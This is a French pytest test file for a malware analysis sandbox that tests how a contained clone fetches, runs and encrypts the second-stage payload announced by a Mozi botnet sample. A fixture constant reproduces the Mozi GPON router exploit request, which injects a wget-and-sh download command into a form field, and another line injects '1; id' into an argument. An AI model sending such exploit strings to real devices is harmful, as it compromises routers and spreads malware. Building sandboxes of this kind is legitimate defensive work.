# SPDX-License-Identifier: LicenseRef-CMSD-1.0
# Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
# Source-Disclosed License — All rights reserved except as expressly granted.
# See LICENCE-CMSD-1.0.md for terms.

"""#4657 : seconde charge annoncée par la charge (Mozi : « wget http://%s:%d/Mozi.m »), tirée DANS le clone à sa
propre adresse, exécutée comme la charge et évaluée explicitement ; exécution de la charge évaluée par relevés."""
import hashlib
import json
import os
import subprocess
import sys
from pathlib import Path

import pytest

PKG = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(PKG))
from sas_banc import passage, zipae  # noqa: E402
from sas_banc.clone import Chemins, Clone, ErreurBanc  # noqa: E402
from test_passage import ELF_ARM, banc  # noqa: E402,F401 — fixture partagée (faux sudo)

CTL = PKG / "sbin" / "secubox-sas-bancctl"
NOM = "banc-20261210120000-0123abcd"
ELF_MIPS = b"\x7fELF\x01\x02\x01" + b"\x00" * 9 + b"\x00\x02" + (8).to_bytes(2, "big") + b"\x00" * 40
ANNONCE = "POST /GponForm/diag_Form?images/ HTTP/1.1\r\n\r\nXWebPageName=diag&diag_action=ping&wan_conlist=0" \
          "&dest_host=``;wget+http://192.168.1.1:8088/Mozi.m+-O+->/tmp/gpon80;sh+/tmp/gpon80&ipv=0"


# --- fonctions pures ------------------------------------------------------------------------------------------------

def test_nom_lance_sous_qemu_et_natif():
    q = {"exe": "/usr/bin/qemu-mips-static",
         "cmdline": "/usr/bin/qemu-mips-static -strace -E QEMU_STRACE=1 -E QEMU_LOG_FILENAME=/tmp/.b-%d /tmp/banc/s1 x"}
    assert passage._nom_lance(q) == "s1"
    assert passage._nom_lance({"exe": "/usr/bin/qemu-arm-static", "cmdline": "/usr/bin/qemu-arm-static /tmp/a"}) == "a"
    assert passage._nom_lance({"exe": "/usr/bin/qemu-arm-static", "cmdline": "/usr/bin/qemu-arm-static -strace"}) == ""
    assert passage._nom_lance({"exe": "/bin/busybox", "cmdline": "/bin/busybox sleep 3600"}) == "busybox"
    assert passage._nom_lance({"exe": None, "cmdline": None}) == ""
    assert passage._charge_vue(q) and not passage._charge_vue({"exe": "/bin/busybox"})


def test_annonces_c2_et_flux_bornees(tmp_path):
    (tmp_path / "c2").mkdir()
    (tmp_path / "c2" / "001-1.2.3.4_80.bin").write_text(ANNONCE * 3)
    (tmp_path / "c2" / "002-1.2.3.4_80.bin").write_text("wget%20http://1.1.1.1:81/Mozi.a http://h:99999/x "
                                                        "http://h:80/../x")
    (tmp_path / "c2" / "003.txt").write_text("http://h:1/ignore")  # seuls les .bin du puits
    (tmp_path / "flux.jsonl").write_text('{"chemin":"http://h:8088/Mozi.m"}\n')
    cible = tmp_path / "ailleurs.bin"
    cible.write_text("http://h:7/lien")
    (tmp_path / "c2" / "004-lien.bin").symlink_to(cible)  # jamais suivi
    a = passage._annonces(tmp_path)
    assert a[0] == (8088, "Mozi.m") and (81, "Mozi.a") in a and (7, "lien") not in a
    assert all(p <= 65535 and ".." not in n for p, n in a) and len(a) <= passage.SECONDES_MAX
    assert passage._annonces(tmp_path / "absent") == []


def test_statut_seconde():
    s = passage._statut_seconde
    assert s({"preuves": [{"pid": 1}]}) == "executee"
    assert s({"preuves": [], "code_sortie": 127}) == "non_executable"
    assert s({"preuves": [], "raison": "arch_inconnue"}) == "non_executable"
    assert s({"preuves": [], "code_sortie": 0, "appels_traces": 3}) == "executee_sortie"
    assert s({"preuves": [], "code_sortie": 0, "appels_traces": 0}) == "non_vue"
    assert s({"preuves": [], "code_sortie": None}) == "non_vue"


def test_clone_tirer_refuse_arguments(tmp_path):
    c = Clone(Chemins(tmp_path), NOM)
    for port, nom in ((0, "Mozi.m"), (65536, "Mozi.m"), ("80", "Mozi.m"), (True, "Mozi.m"), (80, "../x"),
                      (80, "a/b"), (80, "a..b"), (80, ".x"), (80, "")):
        with pytest.raises(ErreurBanc):
            c.tirer(port, nom)


# --- passage complet (faux sudo) ------------------------------------------------------------------------------------

@pytest.fixture
def ver(banc, monkeypatch, tmp_path):  # noqa: F811
    monkeypatch.setattr(passage, "RELEVE_PROCESSUS", 2.0)  # ×ECHELLE 0.02 : 40 ms
    sec = tmp_path / "Mozi.m"
    sec.write_bytes(ELF_MIPS)
    monkeypatch.setenv("FAUX_PROCESSUS", "1")
    monkeypatch.setenv("FAUX_ANNONCE", ANNONCE)
    monkeypatch.setenv("FAUX_SECONDE", str(sec))
    return banc


def _tirages(banc):  # noqa: F811
    f = Path(os.environ["FAUX_DIR"]) / "tirages.jsonl"
    return [json.loads(x) for x in f.read_text().splitlines()] if f.exists() else []


def test_seconde_tiree_du_clone_executee_et_evaluee(ver):
    dossier = passage.passer(ver.echantillon, 60, ver.c)
    r = json.loads((dossier / "rapport.json").read_text())
    nom = "banc-" + r["id"]
    assert r["execution_charge"]["statut"] == "executee" and r["execution_charge"]["preuves"][0]["pid"] == 4242
    # annonce (gabarit 8088) refusée, puis le nom annoncé demandé sur le port réellement ouvert du clone
    t = _tirages(ver)
    assert t[0] == [nom, "8088", "Mozi.m"] and [nom, "41234", "Mozi.m"] in t
    sha = hashlib.sha256(ELF_MIPS).hexdigest()
    tiree = [x for x in r["secondes_charges"] if x["statut"] == "tiree"]
    assert tiree == [{"port": 41234, "nom": "Mozi.m", "statut": "tiree", "taille": len(ELF_MIPS), "sha256": sha,
                      "annonce": False, "identique_a_la_charge": False}]
    # gardée CHIFFRÉE, jamais en clair
    assert zipae.lire_tout((dossier / "charges" / f"{sha}.zip").read_bytes())[0][1] == ELF_MIPS
    assert not list(dossier.rglob("Mozi.m"))
    s = ver.sudo()
    # déposée en s1 et exécutée APRÈS la fenêtre de la charge (tuée), sous qemu de SON architecture, même compte
    assert s.index(["tuer", nom, "invite"]) < s.index(["deposer", nom, "s1"]) < s.index(["executer", nom, "mips", "invite", "s1"])
    assert s.index(["executer", nom, "mips", "invite", "s1"]) < s.index(["capture-fin", r["id"]]) < s.index(["arreter", nom])
    es = r["execution_seconde"]
    assert es["statut"] == "executee" and es["arch"] == "mips" and es["nom"] == "Mozi.m" and es["sha256"] == sha
    assert es["preuves"] and all("/tmp/banc/s1" in p["cmdline"] for p in es["preuves"])
    assert es["identique_a_la_charge"] is False and (dossier / "seconde" / "strace.txt").exists()
    assert any(x.get("genre") == "seconde" for x in r["executions"])


def test_seconde_identique_executee_quand_meme(ver, monkeypatch, tmp_path):
    sec = tmp_path / "meme"
    sec.write_bytes(ELF_ARM)
    monkeypatch.setenv("FAUX_SECONDE", str(sec))
    r = json.loads((passage.passer(ver.echantillon, 60, ver.c) / "rapport.json").read_text())
    assert r["execution_seconde"]["identique_a_la_charge"] is True
    assert r["execution_seconde"]["statut"] == "executee" and r["execution_seconde"]["arch"] == "arm"


@pytest.mark.parametrize("env,statut", [({"FAUX_SECONDE_RC": "127"}, "non_executable"),
                                        ({"FAUX_SECONDE_SORT": "1"}, "executee_sortie")])
def test_seconde_statuts_de_sortie(ver, monkeypatch, env, statut):
    for k, v in env.items():
        monkeypatch.setenv(k, v)
    r = json.loads((passage.passer(ver.echantillon, 60, ver.c) / "rapport.json").read_text())
    assert r["execution_seconde"]["statut"] == statut


def test_seconde_arch_inconnue_jamais_lancee(ver, monkeypatch, tmp_path):
    sec = tmp_path / "script"
    sec.write_bytes(b"#!/bin/sh\necho\n")
    monkeypatch.setenv("FAUX_SECONDE", str(sec))
    dossier = passage.passer(ver.echantillon, 60, ver.c)
    r = json.loads((dossier / "rapport.json").read_text())
    assert r["execution_seconde"]["statut"] == "non_executable"
    assert not any(x[:1] == ["executer"] and "s1" in x for x in ver.sudo())


def test_vie_du_clone_epuisee_non_evaluee(ver, monkeypatch):
    monkeypatch.setattr(passage, "VIE_CLONE", 50)
    r = json.loads((passage.passer(ver.echantillon, 60, ver.c) / "rapport.json").read_text())
    assert r["execution_seconde"]["statut"] == "non_evaluee" and r["execution_seconde"]["raison"] == "vie_du_clone"
    assert not any("s1" in x for x in ver.sudo())


def test_sans_annonce_rien_tire(ver, monkeypatch):
    monkeypatch.delenv("FAUX_ANNONCE")
    r = json.loads((passage.passer(ver.echantillon, 60, ver.c) / "rapport.json").read_text())
    assert r["execution_charge"]["statut"] == "executee"
    assert r["secondes_charges"] == [] and r["execution_seconde"] is None and _tirages(ver) == []


def test_charge_non_vue_et_non_evaluee(banc, monkeypatch):  # noqa: F811
    monkeypatch.setattr(passage, "RELEVE_PROCESSUS", 2.0)
    r = json.loads((passage.passer(banc.echantillon, 60, banc.c) / "rapport.json").read_text())
    assert r["execution_charge"]["statut"] == "non_evaluee"  # relevé illisible
    monkeypatch.setenv("FAUX_PROCESSUS", "1")
    monkeypatch.setenv("FAUX_QEMU", "")
    os.environ["FAUX_SECONDE_SORT"] = ""
    # charge qui ne laisse aucun processus : seul l'init est relevé
    (Path(os.environ["FAUX_DIR"]) / "vivant").unlink(missing_ok=True)
    monkeypatch.setattr(passage, "_charge_vue", lambda x: False)
    r = json.loads((passage.passer(banc.echantillon, 60, banc.c) / "rapport.json").read_text())
    assert r["execution_charge"]["statut"] == "non_vue" and r["execution_charge"]["releves"] >= 1


# --- verbes root (mode essai) ---------------------------------------------------------------------------------------

def _essai(tmp_path, *args, pid="777"):
    r = tmp_path / "essai"
    (r / "bin").mkdir(parents=True, exist_ok=True)
    (r / "data/lxc/sas-banc-clones" / NOM).mkdir(parents=True, exist_ok=True)
    (r / "bin/lxc-info").write_text(f"#!/bin/sh\necho {pid}\n")
    (r / "bin/lxc-attach").write_text(f"#!/bin/sh\nprintf '%s\\n' \"$@\" > '{r}/attach'\nprintf CORPS\n")
    for n in ("lxc-info", "lxc-attach"):
        (r / "bin" / n).chmod(0o755)
    env = dict(os.environ, SECUBOX_SAS_BANC_ESSAI=str(r))
    p = subprocess.run([str(CTL), *args], capture_output=True, text=True, env=env)
    audit = r / "var/log/secubox/audit.log"
    return p, (audit.read_text() if audit.exists() else ""), r


def _proc(r, pid, ns, exe, cmd):
    d = r / "proc" / str(pid)
    (d / "ns").mkdir(parents=True)
    (d / "ns/pid").symlink_to(f"pid:[{ns}]")
    (d / "exe").symlink_to(exe)
    (d / "cmdline").write_bytes(cmd.replace(" ", "\0").encode() + b"\0")
    (d / "comm").write_text(os.path.basename(exe)[:15] + "\n")


@pytest.mark.skipif(os.geteuid() == 0, reason="mode essai refusé sous root")
def test_ctl_processus_espace_du_clone_et_ports(tmp_path):
    _, _, r = _essai(tmp_path, "processus", "x")
    _proc(r, 777, 1, "/bin/busybox", "/bin/busybox sleep 3600")
    _proc(r, 800, 1, "/usr/bin/qemu-mips-static", "/usr/bin/qemu-mips-static -strace /tmp/banc/x")
    _proc(r, 900, 2, "/usr/sbin/sshd", "sshd")  # hors de l'espace de pid du clone
    (r / "proc/777/net").mkdir()
    (r / "proc/777/net/tcp").write_text(
        "  sl  local_address rem_address   st\n"
        "   0: 00000000:A112 00000000:0000 0A 0\n"
        "   1: 0200650A:0050 0100650A:9C40 01 0\n")
    p, _, _ = _essai(tmp_path, "processus", NOM)
    assert p.returncode == 0, p.stderr
    d = json.loads(p.stdout)
    assert [x["pid"] for x in d["processus"]] == [777, 800] and d["ecoute_tcp"] == [0xA112]
    assert d["processus"][1]["cmdline"] == "/usr/bin/qemu-mips-static -strace /tmp/banc/x"
    p, _, _ = _essai(tmp_path, "processus", NOM, pid="1; id")
    assert p.returncode == 1


@pytest.mark.skipif(os.geteuid() == 0, reason="mode essai refusé sous root")
def test_ctl_tirer_adresse_du_clone_seulement_et_audit(tmp_path):
    p, audit, r = _essai(tmp_path, "tirer", NOM, "41234", "Mozi.m")
    assert p.returncode == 0 and p.stdout == "CORPS"
    a = (r / "attach").read_text().splitlines()
    assert a[-1] == "http://10.101.0.2:41234/Mozi.m" and "-u" in a and "1000" in a and "--clear-env" in a
    assert '"event":"banc_seconde"' in audit and "tirer_41234" in audit
    # relecture #4657 : le résultat est audité, pas seulement la demande
    assert '"event":"banc_seconde_resultat"' in audit and "tirer_41234_ok" in audit


@pytest.mark.skipif(os.geteuid() == 0, reason="mode essai refusé sous root")
def test_ctl_tirer_processus_refus(tmp_path):
    for args in (["tirer", NOM, "0", "Mozi.m"], ["tirer", NOM, "65536", "Mozi.m"], ["tirer", NOM, "080", "M"],
                 ["tirer", NOM, "80", "../x"], ["tirer", NOM, "80", "a/b"], ["tirer", NOM, "80", "a..b"],
                 ["tirer", NOM, "80", "x\ny"], ["tirer", NOM, "80"], ["tirer", "banc-x", "80", "M"],
                 ["tirer", NOM, "80", "M", "en-trop"], ["tirer", NOM, "1.2.3.4:80", "M"],
                 ["processus"], ["processus", "banc-../x"], ["processus", NOM, "en-trop"],
                 ["deposer", NOM, "s2"], ["executer", NOM, "sh", "invite", "s1"]):
        p, audit, _ = _essai(tmp_path, *args)
        assert p.returncode == 2, args
        assert "banc_seconde" not in audit


def test_sudoers_et_unites_4657():
    s = (PKG / "debian/secubox-sas-banc.sudoers").read_text()
    assert "bancctl processus banc-*" in s and "bancctl tirer banc-* * *" in s
    assert "RuntimeMaxSec=22800" in (PKG / "systemd/secubox-sas-banc@.service").read_text()
    assert passage.VIE_CLONE == 600 and passage.DUREE_MAX == 240
    # aucune règle nft ouverte pour la seconde charge : trafic local au clone
    assert "10.101.0.2" not in (PKG / "nft/secubox-sas-banc.nft").read_text()
